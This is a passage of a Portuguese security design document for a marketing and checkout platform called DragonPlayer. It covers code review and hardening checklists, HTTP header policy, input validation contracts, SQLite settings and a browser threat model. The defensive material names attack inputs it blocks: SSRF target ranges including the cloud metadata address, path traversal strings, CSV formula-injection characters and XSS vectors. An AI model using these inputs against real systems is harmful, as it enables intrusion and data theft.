| **Acesso indevido de um cliente a pedidos/dados de outro na `UserDashboard`** | Alto (exposição de histórico de compra) | Média (sem IDOR guard) | Filtro autoritativo por `ownerId` em todas as queries SQLite + UUID v4 não sequencial + testes negativos `NEG-AUTH-05` | **Muito Baixo** |
| **Reuso de dados reais de leads em ambiente de desenvolvimento** | Alto (vazamento acidental) | Média (sem governança) | Política estrita de 100% dados sintéticos em Dev/Staging e exclusão de `*.sqlite*` no `.gitignore`/`.dockerignore` | **Muito Baixo** |

---

## 15. Checklists Executáveis de Secure Code Review, Hardening em Produção & Governança Contínua

Para transformar os princípios arquiteturais deste documento em prática cotidiana repetível, esta seção consolida **checklists objetivos** para revisão de código (*Pull Requests*), validação pré-produção e governança contínua do DragonPlayer.

### 15.1 Checklist de Secure Code Review (Pull Requests)

Todo Pull Request que altere rotas da API, regras de funil/checkout, integrações externas, módulos de segurança ou fluxos de dados deve ser validado contra os critérios abaixo antes do merge:

#### A) Criptografia & Gestão de Segredos (`server/security/crypto.ts`, `src/security/*`)
- [ ] Nenhuma chave, token, senha, segredo NixPay, token Telegram/WhatsApp ou Evolution API Key foi inserida *hardcoded* no código ou em arquivos de configuração versionados.
- [ ] Toda nova credencial ou snapshot de sessão persistido em banco/disco passa obrigatoriamente por `server/security/crypto.ts` (AES-256-GCM com IV único de 12 bytes CSPRNG e verificação de `authTag`).
- [ ] Nenhum segredo decifrado é retornado em respostas HTTP `GET`, serializado em `console.log`, incluído em exceções lançadas ao cliente ou gravado na `HistoryTab` / alertas Telegram.
- [ ] Comparações de assinaturas HMAC ou segredos utilizam exclusivamente `crypto.timingSafeEqual` com verificação prévia de comprimento dos buffers.
- [ ] Nenhum estado sensível no frontend é gravado diretamente em `localStorage`/`sessionStorage` sem passar por `src/security/secureStorage.ts`.

#### B) Autenticação, Autorização & Isolamento (`server/security/authMiddleware.ts`)
- [ ] Toda nova rota administrativa (`/api/admin/*`) aplica explicitamente o middleware de autenticação HMAC-SHA-256 (política *deny-by-default*).
- [ ] Toda nova rota da `UserDashboard` valida explicitamente a propriedade do recurso (`ownerId`) no `node:sqlite`, prevenindo BOLA/IDOR.
- [ ] Nenhuma decisão de preço, desconto, status de pagamento ou privilégio administrativo confia em valores vindos do corpo JSON ou query string do cliente.
- [ ] Novas rotas públicas possuem configuração explícita de Rate Limiting adequada ao seu custo computacional.

#### C) Validação de Entrada (`zod` v4) & Persistência (`node:sqlite`)
- [ ] 100% dos inputs externos (`req.body`, `req.params`, `req.query`, headers customizados e linhas de CSV) são validados por schemas estritos `zod` v4 com limites de tamanho (`max`) e remoção de campos desconhecidos.
- [ ] 100% das queries no `node:sqlite` utilizam *prepared statements* parametrizados — zero interpolação de strings (`${...}`) em SQL.
- [ ] Parâmetros dinâmicos de ordenação (`ORDER BY`) ou filtro de colunas passam por allowlist estática fechada.
- [ ] Operações compostas (reconciliação NixPay, importação em lote, Opt-out + histórico) executam dentro de transações atômicas explícitas.

#### D) Webhooks (NixPay & Captação) e Proteção Anti-SSRF
- [ ] Alterações no webhook NixPay preservam o `rawBody` intacto antes do parsing JSON para verificação da assinatura HMAC.
- [ ] Eventos de pagamento validam janela anti-replay (timestamp), idempotência (`UNIQUE eventId`), valor pago (`paidAmount`) e transições válidas da máquina de estados.
- [ ] Alterações em `/api/webhooks/capture/:sourceId` mantêm o isolamento de credencial por `sourceId` e escopo estrito de escrita.
- [ ] Qualquer chamada HTTP de saída para URL configurável por usuário/admin passa pelo validador anti-SSRF (HTTPS, bloqueio pós-DNS de RFC 1918/loopback/link-local `169.254.169.254`, sem redirecionamentos abertos e com timeout).

#### E) Upload (`multer`), Exportação CSV & Conformidade LGPD
- [ ] Uploads via `multer` respeitam limites de tamanho/MIME, descartam `originalname` (anti-Path Traversal) e limpam buffers/arquivos temporários em bloco `finally`.
- [ ] Qualquer nova coluna ou rotina de exportação CSV aplica o sanitizador contra **CSV Formula Injection** (`=`, `+`, `-`, `@`, `\t`, `\r`).
- [ ] Qualquer novo fluxo ou canal de disparo omnichannel executa obrigatoriamente a verificação atômica da **Lista de Supressão (Opt-out)** e de **Opt-in** imediatamente antes da transmissão individual.
- [ ] Importações em lote (12.000+ leads) nunca sobrescrevem um registro existente de `OPT_OUT` para ativo.

#### F) Automação `playwright-core` & Frontend
- [ ] Novos fluxos Playwright utilizam exclusivamente o diretório isolado `server/data/instances/<uuid>/user-data` (com `<uuid>` validado via `zod` v4 + `path.resolve`).
- [ ] Todo browser/contexto/página possui timeout explícito e rotina de encerramento garantido (`try/finally`) para evitar processos órfãos.
- [ ] Nenhum componente React renderiza dados de leads, mensagens ou parâmetros UTM com `dangerouslySetInnerHTML`.

---

### 15.2 Checklist de Hardening Pré-Produção (Deploy & Infraestrutura)

Antes de promover qualquer release do DragonPlayer ou provisionar um novo ambiente de produção, a equipe de operações/engenharia deve certificar integralmente os itens abaixo:

#### 1. Container Docker & Sistema Operacional Host
- [ ] Imagem construída via *multi-stage build* com `npm ci --omit=dev` e `.dockerignore` bloqueando `.git`, `.env*`, `server/data/` e artefatos locais.
- [ ] Container executando estritamente como **usuário não-root** (`id -u` != `0`).
- [ ] `cap_drop: ["ALL"]`, `security_opt: ["no-new-privileges:true"]` e `init: true` (`tini`) ativos no compose/orquestrador.
- [ ] Limites de cgroups (`mem_limit`, `cpus`, `shm_size`, `pids_limit`) configurados e testados sob carga de instâncias `playwright-core`.
- [ ] Nenhuma porta de depuração (`9222` Chrome DevTools, `9229` Node Inspector) exposta; apenas a porta da API acessível na rede bridge interna do Reverse Proxy.

#### 2. Borda TLS, `helmet` v9 & CORS
- [ ] Terminação **HTTPS TLS 1.2+/1.3** ativa no Reverse Proxy com redirecionamento automático de HTTP (`80`) para HTTPS (`443`).
- [ ] `helmet` v9 ativo em modo de produção com CSP restritiva, `HSTS`, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff` e `X-Powered-By` desabilitado.
- [ ] `CORS` configurado exclusivamente com os domínios oficiais de produção (zero `localhost`, zero wildcard `*` com credenciais).
- [ ] `trust proxy` configurado apenas para o hop exato do Reverse Proxy confiável (impedindo spoofing do cabeçalho `X-Forwarded-For` para burlar Rate Limiting).

#### 3. Volumes Persistentes, `.secrets.json` & Banco `node:sqlite`
- [ ] Diretório `server/data/` montado em volume persistente dedicado fora de qualquer raiz estática pública, com permissão `0700` pertencente ao UID do usuário não-root da aplicação.
- [ ] Arquivo `server/data/.secrets.json` com permissão `0600`, contendo chaves de 256 bits exclusivas de produção geradas via CSPRNG.
- [ ] Verificação manual (`curl` / teste automatizado) confirmando que `/server/data/.secrets.json` e `/.secrets.json` retornam `404`/`403`.
- [ ] Modo WAL e integridade do banco `node:sqlite` verificados (`PRAGMA integrity_check` retornando `ok`).

#### 4. Integrações, Circuit Breaker, Observabilidade & Backup
- [ ] Credenciais de produção NixPay, Telegram, WhatsApp Business Cloud API e Evolution API cadastradas exclusivamente pelo fluxo cifrado (AES-256-GCM) e validadas com disparo/teste controlado.
- [ ] Limites por minuto e diários por canal calibrados conforme o tier da conta comercial e **Circuit Breaker** ativo.
- [ ] Canal administrativo de alertas críticos no Telegram testado e confirmado sem vazamento de segredos ou PII no corpo do alerta.
- [ ] Rotina diária de backup consistente do SQLite configurada com **Separação de Custódia (*Split Custody*)** em relação ao backup de `.secrets.json`.
- [ ] Suíte de testes negativos de segurança (Seção 10) executada com 100% de aprovação na versão candidata a release.

---

### 15.3 Cadência de Governança & Manutenção Contínua de Segurança

| Periodicidade | Atividade de Governança & Segurança | Responsável / Evidência |
| :--- | :--- | :--- |
| **Contínua (Por PR)** | Secure Code Review (Checklist 15.1), validação `zod` v4, tipagem estrita e suíte de testes negativos | Engenharia / CI Quality Gates |
| **Semanal** | Revisão de alertas críticos da `HistoryTab` / Telegram, verificação de `npm audit` e saúde de instâncias `playwright-core` (ausência de órfãos) | Operações / Engenharia |
| **Mensal** | Atualização de patches de segurança do runtime Node.js, imagem base Docker, Chromium e revisão de taxas de erro do Circuit Breaker | Engenharia / DevSecOps |
| **Trimestral** | Simulação completa de Restore (DRP), auditoria de permissões de volumes (`0700`/`0600`), revisão de acessos administrativos e revisão de conformidade LGPD (Opt-out/retenção) | Engenharia / Controlador |
| **Semestral (180 dias)** | Rotação planejada de `MASTER_ENCRYPTION_KEY` (`v1 -> v2`), rotação de `ADMIN_HMAC_SECRET`, revisão da Modelagem STRIDE e atualização dos Runbooks | Engenharia / Segurança |

---

### 15.4 Glossário Técnico de Segurança Aplicado ao DragonPlayer

| Termo / Sigla | Definição no Contexto Arquitetural do DragonPlayer |
| :--- | :--- |
| **AEAD (Authenticated Encryption with Associated Data)** | Modo criptográfico (**AES-256-GCM**) que garante simultaneamente confidencialidade, integridade e autenticidade por meio de uma tag (`authTag`) de 128 bits. |
| **BOLA / IDOR** | *Broken Object Level Authorization / Insecure Direct Object Reference* — tentativa de acessar pedidos ou dados de outro usuário alterando um ID na URL; mitigado por validação de `ownerId` + UUID v4. |
| **Circuit Breaker** | Padrão de resiliência que interrompe automaticamente disparos de campanha (`OPEN`) após falhas consecutivas ou erros críticos (`401`/`403`/`429`), protegendo a reputação dos canais. |
| **CSPRNG** | *Cryptographically Secure Pseudorandom Number Generator* (`crypto.randomBytes`), usado na geração de IVs de 12 bytes, chaves de 256 bits e UUIDs. |
| **CSV Formula Injection** | Ataque em que dados cadastrados por terceiros começam com `=`, `+`, `-`, `@`, `\t` ou `\r` para executar fórmulas maliciosas ao abrir um CSV exportado em planilhas. |
| **Fail-Closed** | Princípio segundo o qual qualquer falha de verificação criptográfica, expiração, exceção ou configuração ausente resulta em negação imediata de acesso ou bloqueio da ação. |
| **HMAC-SHA-256** | *Hash-based Message Authentication Code* sobre SHA-256 usado para assinar tokens administrativos e validar webhooks NixPay, sempre verificado via `crypto.timingSafeEqual`. |
| **Idempotência Transacional** | Garantia no `node:sqlite` de que reentregas duplicadas de um mesmo webhook NixPay produzam exatamente o mesmo efeito final uma única vez. |
| **NDA (Non-Disclosure Agreement)** | Acordo contratual de sigilo e não divulgação que rege o desenvolvimento freelance do DragonPlayer para a empresa do ecossistema Dragon Play. |
| **Opt-in / Lista de Supressão (Opt-out)** | Mecanismos centrais de conformidade LGPD que exigem consentimento registrado e bloqueiam atomicamente disparos para titulares descadastrados. |
| **Split Custody (Separação de Custódia)** | Prática de armazenar backups do banco SQLite e backups das chaves mestras (`.secrets.json`) em cofres/repositórios fisicamente e logicamente separados. |
| **SSRF (Server-Side Request Forgery)** | Tentativa de induzir o servidor a fazer requisições HTTP internas (ex.: `127.0.0.1`, rede Docker, `169.254.169.254`) via Webhooks HTTP configuráveis. |
| **STRIDE** | Metodologia de modelagem de ameaças cobrindo *Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service* e *Elevation of Privilege*. |

---

### 15.5 Referências Normativas & Padrões Técnicos Adotados

- **OWASP Top 10 (2021 / 2025):** Guia de riscos críticos em aplicações web e APIs.
- **OWASP ASVS v4.0.3 (Nível 2):** *Application Security Verification Standard* para aplicações com transações financeiras e PII.
- **OWASP Cheat Sheet Series:** *Cryptographic Storage*, *SQL Injection Prevention*, *Server-Side Request Forgery Prevention*, *CSV Injection* e *REST Security*.
- **NIST SP 800-38D:** *Recommendation for Block Cipher Modes of Operation: Galois/Counter Mode (GCM) and GMAC*.
- **NIST SP 800-57:** *Recommendation for Key Management* (Ciclo de Vida e Separação de Chaves).
- **NIST SP 800-61 Rev. 2:** *Computer Security Incident Handling Guide* (Playbook de Resposta a Incidentes).
- **CIS Docker Benchmark:** Diretrizes de hardening de containers, execução não-root, capabilities e isolamento de volumes.
- **Lei nº 13.709/2018 (LGPD):** Lei Geral de Proteção de Dados Pessoais (Brasil).
- **Lei nº 9.609/1998 e Lei nº 9.610/1998:** Proteção da Propriedade Intelectual de Programa de Computador e Direitos Autorais (Brasil).

---

### Controle de Revisão Documental

| Versão | Data | Autor | Classificação | Resumo da Revisão |
| :---: | :---: | :--- | :---: | :--- |
| `1.0.0` | Dezembro 2026 | **Daniel Sobral** | `TLP:CLEAR` (Sanitizado NDA) | Versão completa de portfólio cobrindo política NDA, criptografia AES-256-GCM/HMAC-SHA-256, STRIDE, OWASP Top 10/ASVS L2, LGPD, `playwright-core`, Docker, Circuit Breaker, Playbook de Incidentes, Matriz de Testes Negativos e Checklists. |

> **Aviso Final de Confidencialidade:** Este documento foi integralmente sanitizado em conformidade com o termo [LICENSE-NDA.md](../LICENSE-NDA.md). Nenhum código-fonte proprietário, chave criptográfica, credencial de integração, endpoint privado ou dado pessoal real de leads/clientes integra esta publicação.

---

## Apêndice A — Especificação Detalhada de Contratos de Segurança, Headers HTTP & Comportamento *Anti-Oracle*

Este apêndice aprofunda os contratos técnicos de borda da API do DragonPlayer, demonstrando como as respostas HTTP, os esquemas de validação (`zod` v4) e o tratamento de erros são desenhados para minimizar o vazamento de informação (*Information Leakage*) e impedir ataques de enumeração.

### A.1 Perfil de Cabeçalhos HTTP em Produção (`helmet` v9 + Reverse Proxy)

Toda resposta emitida pela API Express do DragonPlayer em ambiente de produção aplica cabeçalhos defensivos consistentes, diferenciando rotas públicas de rotas autenticadas (`AdminPanel` e `UserDashboard`):

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:; frame-ancestors 'none'; object-src 'none'; base-uri 'self'; form-action 'self'
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=()
Cache-Control: no-store, no-cache, must-revalidate, private
Pragma: no-cache
Vary: Origin
```

#### Justificativa de Cada Diretiva Complementar

1. **`Cache-Control: no-store, no-cache, must-revalidate, private` (Rotas Autenticadas):** Impede que navegadores, proxies corporativos ou CDNs armazenem em cache respostas contendo dados de leads, histórico da `HistoryTab`, QR codes de pareamento ou informações da `UserDashboard`.
2. **`Permissions-Policy` Restritiva:** Desabilita explicitamente APIs sensíveis do navegador (`camera`, `microphone`, `geolocation`, `payment`) que o DragonPlayer não utiliza, reduzindo o impacto potencial caso qualquer script de terceiros tente abusar de recursos do dispositivo.
3. **`Vary: Origin`:** Obrigatório em conjunto com CORS baseado em allowlist, garantindo que caches intermediários jamais sirvam respostas com cabeçalho `Access-Control-Allow-Origin` de uma origem para outra.
4. **Ausência de Headers de Fingerprinting:** Remoção garantida de `X-Powered-By` e supressão de versões detalhadas de servidor no Reverse Proxy (`server_tokens off`).

### A.2 Contratos Conceituais de Validação (`zod` v4) nas 5 Fronteiras Críticas

Abaixo estão documentadas as regras de contrato aplicadas nas cinco fronteiras de maior exposição da plataforma (sem reprodução de código proprietário, apresentando estritamente as invariantes de segurança):

#### Fronteira 1 — Formulário Público de Captação (Landing Page / Funil)
- `name`: string trimada, mínimo 2 caracteres, máximo 120 caracteres; rejeita caracteres de controle ASCII (`\x00-\x1F`).
- `phone`: string normalizada para formato canônico E.164 (ex.: `+55...`), validada por comprimento e dígitos numéricos estritos.
- `email`: formato RFC válido, normalizado em lowercase, máximo 254 caracteres.
- `optIn`: booleano explícito indicando consentimento registrado na origem (nunca assumido silenciosamente quando ausente em fluxos que exigem consentimento).
- `utm_*`: strings opcionais com máximo 128 caracteres e charset restrito `[a-zA-Z0-9._-]`.
- **Política de Campos Extras:** `.strip()` ou `.strict()` garantindo descarte absoluto de campos não declarados (`role`, `isAdmin`, `status`, `optOut`, `id`).

#### Fronteira 2 — Webhook de Captação Externa (`/api/webhooks/capture/:sourceId`)
- `params.sourceId`: identificador canônico validado (UUID v4 ou slug estrito `[a-z0-9-]`, máximo 64 caracteres).
- `headers.authorization` / token da fonte: obrigatório, validado contra o segredo cifrado daquele `sourceId` via `crypto.timingSafeEqual`.
- `body`: limite máximo de tamanho de payload no parser Express (ex.: `64kb` para captura unitária), campos de lead validados sob o mesmo contrato estrito de normalização E.164 e `zod` v4.

#### Fronteira 3 — Webhook Financeiro NixPay (`/api/webhooks/nixpay`)
- `rawBody`: preservado intacto como `Buffer` antes da desserialização JSON para cálculo exato do HMAC-SHA-256.
- `headers.signature`: obrigatório, formato hexadecimal/base64 validado, comparado em tempo constante (`timingSafeEqual`).
- `headers.timestamp`: inteiro UNIX validado dentro da janela anti-replay (`|now - timestamp| <= 300s`).
- `body.eventId` / `body.transactionId`: string não vazia de tamanho limitado, usada como chave `UNIQUE` de idempotência no `node:sqlite`.
- `body.amount`: inteiro estritamente positivo (em centavos) confrontado contra o valor esperado no pedido gravado no banco.

#### Fronteira 4 — Cadastro e Execução de Webhook HTTP de Saída (Proteção Anti-SSRF)
- `url`: validada sintaticamente (`new URL()`), exigindo protocolo `https:` em produção e rejeitando credenciais embutidas na URL (`https://user:pass@...`).
- `hostname`: resolvido via DNS nativo (`dns.lookup(..., { all: true })`); **todos** os IPs IPv4 e IPv6 retornados são validados contra faixas reservadas/privadas (RFC 1918, `127.0.0.0/8`, `169.254.0.0/16`, `100.64.0.0/10`, `::1`, `fc00::/7`, `fe80::/10`).
- `headers`: mapa de cabeçalhos restrito em quantidade e tamanho; cabeçalhos sensíveis (`Authorization`, `X-API-Key`) são cifrados via `server/security/crypto.ts` (AES-256-GCM) antes da persistência.

#### Fronteira 5 — Gestão de Instâncias `playwright-core` (`/api/admin/instances/:id`)
- `params.id`: UUID v4 estrito (`zod.string().uuid()`), bloqueando integralmente qualquer tentativa de *Path Traversal* (`..`, `/`, `\`, `%2e%2e`).
- `resolvedPath`: verificação adicional de contorno (`resolvedPath.startsWith(BASE_INSTANCES_DIR + path.sep)`) antes de qualquer operação de disco em `server/data/instances/<id>/user-data`.

### A.3 Matriz de Códigos HTTP de Segurança & Prevenção contra Oráculos (*Anti-Oracle*)

Mensagens de erro excessivamente detalhadas ajudam atacantes a enumerar contas, descobrir estrutura interna de banco ou diferenciar tokens expirados de assinaturas inválidas. O DragonPlayer adota respostas padronizadas e não reveladoras:

| Código HTTP | Cenário de Uso | Corpo Seguro Retornado ao Cliente | O Que NUNCA É Exposto |
| :---: | :--- | :--- | :--- |
| **`400 Bad Request`** | Falha de validação de schema `zod` v4 | `{ "error": "VALIDATION_ERROR", "fields": [...] }` | Queries SQL, nomes de colunas internas ou stack traces |
| **`401 Unauthorized`** | Login inválido, token HMAC expirado/revogado ou assinatura de webhook inválida | `{ "error": "UNAUTHORIZED" }` | Se o usuário existe vs. senha errada, ou qual byte da assinatura falhou |
| **`403 Forbidden`** | Usuário autenticado sem escopo (ex.: `UserDashboard` tentando rota `/api/admin/*`) | `{ "error": "FORBIDDEN" }` | Lista de permissões internas ou regras de RBAC detalhadas |
| **`404 Not Found`** | Recurso inexistente ou pertencente a outro `ownerId` (anti-IDOR) | `{ "error": "NOT_FOUND" }` | Diferença entre "recurso não existe" e "recurso pertence a outro cliente" |
| **`409 Conflict`** | Importação em lote concorrente ou transição de estado inválida | `{ "error": "CONFLICT" }` | Locks internos de banco ou IDs de processos |
| **`413 Payload Too Large`** | Upload `multer` ou corpo JSON acima do teto configurado | `{ "error": "PAYLOAD_TOO_LARGE" }` | Limites de RAM do host ou caminhos de diretório temporário |
| **`429 Too Many Requests`** | Rate limit excedido em login, funil ou webhook | `{ "error": "RATE_LIMITED" }` + header `Retry-After` | Detalhes internos da chave de contagem ou heurística do WAF |
| **`500 Internal Error`** | Erro inesperado ou falha de integridade criptográfica | `{ "error": "INTERNAL_ERROR", "requestId": "<uuid>" }` | Mensagens do OpenSSL, erros `SQLITE_*`, caminhos de arquivo ou variáveis de ambiente |

---

## Apêndice B — Resiliência, Integridade e Segurança de Dados em Escala (`node:sqlite` + 12.000+ Leads)

O uso do driver nativo **`node:sqlite`** traz vantagens expressivas de segurança (zero exposição de porta TCP de banco de dados na rede, superfície mínima de ataque lateral e ausência de drivers nativos terceiros), mas requer configuração criteriosa para operar com **integridade transacional, privacidade LGPD e alta concorrência** sob importações de 12.000+ leads simultâneas a webhooks NixPay e disparos omnichannel.

### B.1 Configurações Defensivas de PRAGMA no `node:sqlite`

Na inicialização da conexão do banco de dados, o servidor aplica diretivas `PRAGMA` específicas voltadas a segurança, durabilidade e prevenção de corrupção:

| Diretiva PRAGMA | Valor Recomendado | Impacto em Segurança, Integridade & Disponibilidade |
| :--- | :--- | :--- |
| `PRAGMA foreign_keys = ON;` | `ON` (Obrigatório) | Garante integridade referencial estrita entre pedidos, leads, campanhas, instâncias e trilhas de histórico — impedindo registros órfãos. |
| `PRAGMA journal_mode = WAL;` | `WAL` (*Write-Ahead Logging*) | Permite leituras concorrentes (painel admin, consultas de Opt-out, `UserDashboard`) sem bloqueio durante escritas em lote ou webhooks NixPay. |
| `PRAGMA synchronous = NORMAL;` (ou `FULL`) | `NORMAL` / `FULL` | Protege contra corrupção do banco em quedas abruptas de energia ou OOM Kill do container Docker. |
| `PRAGMA busy_timeout = 5000;` | `5000 ms` | Evita falhas espúrias `SQLITE_BUSY` sob picos simultâneos de webhook NixPay + importação de lote + worker de campanha. |
| `PRAGMA secure_delete = ON;` | `ON` (Conformidade LGPD) | Sobrescreve com zeros as páginas de disco liberadas após `DELETE` ou `UPDATE`, impedindo recuperação forense de PII apagada por solicitação LGPD (Art. 18, VI). |
| `PRAGMA temp_store = MEMORY;` | `MEMORY` | Evita criação de arquivos temporários contendo dados intermediários de consultas (PII) em `/tmp` do container. |

### B.2 Anatomia do Pipeline Seguro de Importação de 12.000+ Leads

Importar mais de 12.000 registros via CSV em uma aplicação Node.js sem controle de fluxo pode causar pico de memória, travamento do Event Loop (bloqueando webhooks NixPay por vários segundos) ou gravação parcial inconsistente. O pipeline do DragonPlayer executa em **7 estágios determinísticos**:

```mermaid
flowchart TD
    S1["Estágio 1: Recepção multer\nLimite de tamanho + 1 arquivo + descarte de originalname"] --> S2["Estágio 2: Validação de Conteúdo\nVerificação MIME + estrutura de cabeçalhos CSV"]
    S2 --> S3["Estágio 3: Leitura em Fluxo / Chunks\nProcessamento em blocos (ex.: 500 linhas/lote)\nSem bloquear Event Loop"]
    S3 --> S4["Estágio 4: Normalização & Validação zod v4\nTelefone E.164, e-mail lowercase, limites de tamanho"]
    S4 --> S5["Estágio 5: Guarda LGPD (Lista de Supressão)\nPreserva OPT_OUT existente\nNunca reativa titular descadastrado"]
    S5 --> S6["Estágio 6: Upsert Parametrizado (node:sqlite)\nBEGIN IMMEDIATE -> Prepared Statements -> COMMIT por lote"]
    S6 --> S7["Estágio 7: Cleanup & Auditoria\nDescarte garantido (finally) + Relatório na HistoryTab"]
```

#### Garantias Operacionais e de Segurança do Pipeline

1. **Isolamento de Erros por Linha:** Uma linha malformada ou maliciosa (ex.: tentativa de SQLi ou payload de 50 KB em uma célula) é rejeitada individualmente pelo schema `zod` v4 e contabilizada no resumo de linhas ignoradas, sem abortar o processamento legítimo nem travar o servidor.
2. **Prevenção de *Event Loop Starvation*:** Ao dividir os 12.000+ leads em chunks transacionais intermediados por *yield* assíncrono (`setImmediate`), o servidor mantém latência baixa para endpoints críticos em paralelo — como o webhook de pagamento **NixPay** e a verificação de Opt-out.
3. **Integridade de Supressão em Massa:** Antes de inserir ou atualizar cada bloco, o SQL verifica a tabela/índice da Lista de Supressão para assegurar que nenhum lead previamente descadastrado volte a receber campanhas.
4. **Rastreabilidade de Origem:** Todo lote importado recebe um identificador de importação (`batchId`) vinculado ao operador autenticado (`actor_id`), permitindo auditoria posterior ou rollback lógico caso uma lista incorreta seja carregada.

### B.3 Prevenção contra *Lock Contention* sob Concorrência Crítica

Para evitar que operações pesadas de marketing degradem o fluxo financeiro do checkout NixPay:
- **Transações Curtas e Determinísticas:** Nenhuma chamada de rede externa (NixPay, Meta, Telegram, Evolution API ou Webhook HTTP) ocorre **dentro** de uma transação aberta no `node:sqlite`. O padrão estrito é: *Ler estado -> Fechar transação -> Executar I/O de rede -> Abrir transação curta para gravar resultado*.
- **Concorrência Limitada em Importações:** Um semáforo/lock lógico no servidor impede que dois operadores iniciem simultaneamente múltiplos uploads de 12.000+ leads, retornando `409 Conflict` enquanto houver um lote ativo.
- **Checkpoint WAL Controlado:** Manutenção periódica do WAL evita crescimento ilimitado do arquivo `-wal` em disco durante campanhas longas.

---

## Apêndice C — Arquitetura Defensiva do Frontend (`src/security/*`) — Análise de Superfície no Navegador

Embora a segurança autoritativa do DragonPlayer resida sempre no backend Node.js, aplicações modernas de página única (SPA) que concentram **Landing Page pública**, **Área do Cliente (`UserDashboard`)** e **Painel Administrativo (`AdminPanel`)** precisam adotar controles defensivos explícitos no navegador. Um frontend negligente pode amplificar o impacto de um XSS, expor tokens em texto claro no armazenamento local ou permitir que uma sessão abandonada em um computador compartilhado seja reutilizada indevidamente.

### C.1 Modelo de Ameaças Client-Side & Contramedidas

| Ameaça no Navegador | Vetor / Cenário Concreto | Contramedida no DragonPlayer (`src/security/*` + `helmet` v9) |
| :--- | :--- | :--- |
| **Inspeção / Exfiltração de Storage Local** | Leitura trivial de `localStorage` por scripts de terceiros, extensões simples ou acesso físico momentâneo à máquina | `src/security/secureStorage.ts` evita persistência de estado sensível em texto claro, valida integridade na leitura, aplica TTL e limpa automaticamente em logout / `401`. |
| **Clickjacking / UI Redressing** | Site malicioso embute o `AdminPanel` ou o Checkout NixPay em um `<iframe>` transparente para induzir cliques indesejados | Cabeçalhos `X-Frame-Options: DENY` + CSP `frame-ancestors 'none'` reforçados pela verificação de runtime em `src/security/securityGuard.ts`. |
| **Downgrade de Contexto Seguro** | Acesso acidental via HTTP sem criptografia expondo credenciais ou APIs do navegador | HSTS na borda + verificação de `window.isSecureContext` em produção via `securityGuard.ts`, garantindo disponibilidade da Web Crypto API (`e2ee.ts`). |
| **XSS via Dados de Leads / UTMs** | Lead cadastra `<script>` ou `javascript:` no nome ou parâmetro UTM para atacar o operador ao abrir o `AdminPanel` | Escape nativo do React (zero `dangerouslySetInnerHTML`), CSP estrita (`script-src 'self'`), sanitização `zod` v4 no backend e bloqueio de esquemas perigosos. |
| **Persistência de Estado após Revogação** | Operador sofre revogação de sessão (`401`) mas dados anteriores permanecem em memória/estado da SPA | Interceptor global de resposta HTTP limpa imediatamente o estado da aplicação, aciona `secureStorage.clear()` e redireciona para a tela de login limpa. |
| **Vazamento de Segredos no Bundle JS** | Inclusão acidental de chaves privadas em variáveis de build do frontend (`VITE_*`) | Segregação estrita: **zero** segredos de servidor (`MASTER_ENCRYPTION_KEY`, `ADMIN_HMAC_SECRET`, tokens NixPay/Meta/Telegram) existem no ambiente de build do frontend. |

### C.2 Integração dos Módulos `e2ee.ts`, `secureStorage.ts` e `securityGuard.ts`

```mermaid
flowchart LR
    subgraph BROWSER["Runtime do Navegador (SPA DragonPlayer)"]
        SG["src/security/securityGuard.ts\n• Valida Secure Context (HTTPS)\n• Anti-Clickjacking (iframe check)\n• Guarda de integridade de runtime"]
        E2E["src/security/e2ee.ts\n• Web Crypto API nativa (crypto.subtle)\n• Cifragem autenticada client-side\n• Nonces via getRandomValues"]
        SS["src/security/secureStorage.ts\n• Wrapper blindado de storage\n• Verificação de integridade + TTL\n• Wipe determinístico em 401/Logout"]
        UI["Camadas de Interface\nLanding Page | UserDashboard | AdminPanel"]

        SG --> UI
        UI --> SS
        SS <--> E2E
    end

    UI -->|"HTTPS TLS 1.3\nAuthorization: Bearer <HMAC>"| API["Express API + helmet v9\nauthMiddleware.ts (Autoritativo)"]
```

#### Fronteira Explícita de Confiança (O Que o Cliente Faz vs. O Que o Servidor Impõe)

| Responsabilidade | Camada Client-Side (`src/security/*`) | Camada Server-Side (`server/security/*`) |
| :--- | :--- | :--- |
| **Proteção de segredos de canais (NixPay, Meta, Telegram)** | Nunca recebe ou armazena segredos em texto claro (apenas sufixo mascarado) | Cifra/decifra exclusivamente no backend com AES-256-GCM (`crypto.ts`) |
| **Autorização de rotas administrativas e `UserDashboard`** | Apenas controla exibição de UI e redirecionamento de UX | Impõe autoritativamente via `authMiddleware.ts` (`timingSafeEqual` + `ownerId`) |
| **Integridade de armazenamento local** | `secureStorage.ts` detecta adulteração e força reautenticação limpa | Valida assinatura HMAC, `exp` e revogação `jti` a cada requisição |
| **Validação de formulários e uploads** | Feedback imediato de UX ao usuário/operador | Validação autoritativa `zod` v4, limites `multer` e anti-SQLi no `node:sqlite` |

### C.3 Segregação de Fluxos SPA & Limpeza de Memória

1. **Separação de Contextos de Rota:** A Landing Page pública, a `UserDashboard` e o `AdminPanel` operam com contextos de estado completamente distintos, evitando que metadados administrativos ou referências de rotas internas vazem para sessões públicas.
2. **Descarte de QR Codes e Tokens Temporários:** Imagens/strings de pareamento de instâncias (Evolution API / `playwright-core`) mantidas em estado React são limpas imediatamente ao sair do modal ou ao concluir o pareamento.
3. **Resiliência a Erros `401` / `403`:** Qualquer resposta `401 Unauthorized` recebida da API aciona um manipulador centralizado que revoga o estado local no `secureStorage.ts`, cancela requisições pendentes em voo (`AbortController`) e evita loops infinitos de retry.

---

## Apêndice D — Matriz Completa de Rastreabilidade de Segurança (RTM), Due Diligence & *Security Roadmap*

Para recrutadores técnicos, arquitetos de segurança e auditores corporativos que avaliam a maturidade de engenharia do DragonPlayer, a **Matriz de Rastreabilidade de Requisitos de Segurança (RTM)** abaixo conecta de ponta a ponta cada requisito crítico de negócio às suas ameaças STRIDE, padrões de conformidade, módulos de implementação, casos de teste negativos e evidências auditáveis.

### D.1 Matriz de Rastreabilidade de Segurança (RTM — *End-to-End*)

| Req. ID | Requisito de Segurança do DragonPlayer | Ameaça STRIDE | Padrão / Norma | Módulo / Controle Principal | Teste Negativo | Evidência Auditável |
